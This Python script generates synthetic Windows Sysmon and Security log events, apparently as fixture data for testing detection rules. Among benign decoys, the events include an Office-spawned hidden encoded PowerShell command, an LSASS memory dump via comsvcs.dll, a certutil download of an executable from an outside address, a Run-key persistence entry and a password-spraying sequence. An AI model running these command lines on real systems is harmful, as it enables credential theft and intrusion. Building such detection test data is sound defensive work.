"""Regenerate examples/data/events.jsonl (hand-written, Sysmon/Security-like events)."""

import json
from pathlib import Path

SYSMON = "Microsoft-Windows-Sysmon/Operational"
E = []


def ev(**kw: object) -> None:
    kw.setdefault("Computer", "WS-0142.corp.example")
    kw.setdefault("TimeCreated", kw.get("UtcTime"))  # System/TimeCreated, UTC
    kw["RecordId"] = len(E) + 1
    E.append(kw)


ev(
    Channel=SYSMON,
    EventID=1,
    UtcTime="2026-12-01 08:01:12.115",
    Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    OriginalFileName="PowerShell.EXE",
    CommandLine="powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    ParentImage="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=1,
    UtcTime="2026-12-01 08:01:10.002",
    Image="C:\\Windows\\System32\\cmd.exe",
    OriginalFileName="Cmd.Exe",
    CommandLine="cmd.exe /c whoami /all",
    ParentImage="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=1,
    UtcTime="2026-12-01 09:12:44.870",
    Image="C:\\Windows\\System32\\rundll32.exe",
    OriginalFileName="RUNDLL32.EXE",
    CommandLine="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\l.dmp full",
    ParentImage="C:\\Windows\\System32\\cmd.exe",
    User="CORP\\adm-jdoe",
)
ev(
    Channel=SYSMON,
    EventID=1,
    UtcTime="2026-12-01 09:30:00.000",
    Image="C:\\Program Files\\PowerShell\\7\\pwsh.exe",
    OriginalFileName="pwsh.dll",
    CommandLine="pwsh.exe \u2013EncodedCommand ZQBjAGgAbwAgAGgAaQA=",
    ParentImage="C:\\Windows\\explorer.exe",
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=1,
    UtcTime="2026-12-01 10:00:00.000",
    Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    OriginalFileName="PowerShell.EXE",
    CommandLine="powershell.exe -File C:\\Scripts\\inventory.ps1 -Encoding utf8",
    ParentImage="C:\\Windows\\System32\\svchost.exe",
    User="NT AUTHORITY\\SYSTEM",
)
ev(
    Channel=SYSMON,
    EventID=3,
    UtcTime="2026-12-01 08:02:03.551",
    Image="C:\\Windows\\System32\\wscript.exe",
    Initiated="true",
    SourceIp="10.20.4.17",
    DestinationIp="203.0.113.50",
    DestinationPort=443,
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=3,
    UtcTime="2026-12-01 08:02:04.020",
    Image="C:\\Windows\\System32\\wscript.exe",
    Initiated="true",
    SourceIp="10.20.4.17",
    DestinationIp="172.20.1.5",
    DestinationPort=445,
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=3,
    UtcTime="2026-12-01 08:02:05.300",
    Image="C:\\Windows\\System32\\mshta.exe",
    Initiated="true",
    SourceIp="fe80::1c2b:3a4d:5e6f:7081",
    DestinationIp="fe80::aa:bb",
    DestinationPort=80,
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=3,
    UtcTime="2026-12-01 08:02:06.300",
    Image="C:\\Windows\\System32\\mshta.exe",
    Initiated="true",
    SourceIp="2001:db8::10",
    DestinationIp="2606:4700:4700::1111",
    DestinationPort=443,
    User="CORP\\j.doe",
)
ev(
    Channel=SYSMON,
    EventID=13,
    UtcTime="2026-12-01 08:03:00.000",
    EventType="SetValue",
    Image="C:\\Windows\\System32\\reg.exe",
    TargetObject="HKU\\S-1-5-21-1-2-3-1104\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
    Details="C:\\Users\\j.doe\\AppData\\Roaming\\upd\\updater.exe",
)
ev(
    Channel=SYSMON,
    EventID=13,
    UtcTime="2026-12-01 08:03:30.000",
    EventType="SetValue",
    Image="C:\\Windows\\explorer.exe",
    TargetObject="HKU\\S-1-5-21-1-2-3-1104\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive",
    Details='"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe" /background',
)
ev(
    Channel="Security",
    EventID=4688,
    TimeCreated="2026-12-01 08:15:02.640",
    NewProcessName="C:\\Windows\\System32\\certutil.exe",
    CommandLine="certutil.exe -urlcache -split -f http://198.51.100.7/a.txt C:\\Users\\Public\\a.exe",
    ParentProcessName="C:\\Windows\\System32\\cmd.exe",
    SubjectUserName="j.doe",
)
ev(Channel="Security", EventID=4624, TimeCreated="2026-12-01 08:00:41.300", TargetUserName="j.doe", LogonType=3, IpAddress="10.20.4.17")
# A Sysmon event with EventID 13 but from another channel: must not match registry rules.
ev(
    Channel="Application",
    EventID=13,
    TimeCreated="2026-12-01 08:04:00.000",
    Image="C:\\Windows\\System32\\reg.exe",
    TargetObject="HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\X",
    Details="C:\\Users\\Public\\x.exe",
)

# Failed logons (Security 4625). From 10.20.4.99, four different accounts within three
# minutes (plus a machine account, which the example rule ignores): password spraying.
for t, user in [
    ("09:40:02.120", "j.doe"),
    ("09:40:05.410", "a.smith"),
    ("09:40:09.003", "b.jones"),
    ("09:40:11.500", "WS-0142$"),
    ("09:41:40.250", "c.lee"),
    ("09:42:15.000", "j.doe"),
]:
    ev(Channel="Security", EventID=4625, TimeCreated=f"2026-12-01 {t}", TargetUserName=user, LogonType=3, IpAddress="10.20.4.99")
# From 10.20.4.17, one user mistyping their password three times.
for t in ("08:59:10.000", "08:59:20.000", "08:59:31.000"):
    ev(Channel="Security", EventID=4625, TimeCreated=f"2026-12-01 {t}", TargetUserName="j.doe", LogonType=3, IpAddress="10.20.4.17")
# Then a logon from 10.20.4.99 to one of the four accounts: its password was guessed.
ev(Channel="Security", EventID=4624, TimeCreated="2026-12-01 09:43:02.700", TargetUserName="c.lee", LogonType=3, IpAddress="10.20.4.99")

out = Path(__file__).with_name("events.jsonl")
out.write_text("".join(json.dumps(e, ensure_ascii=False) + "\n" for e in E), encoding="utf-8")
print(f"wrote {len(E)} events to {out}")
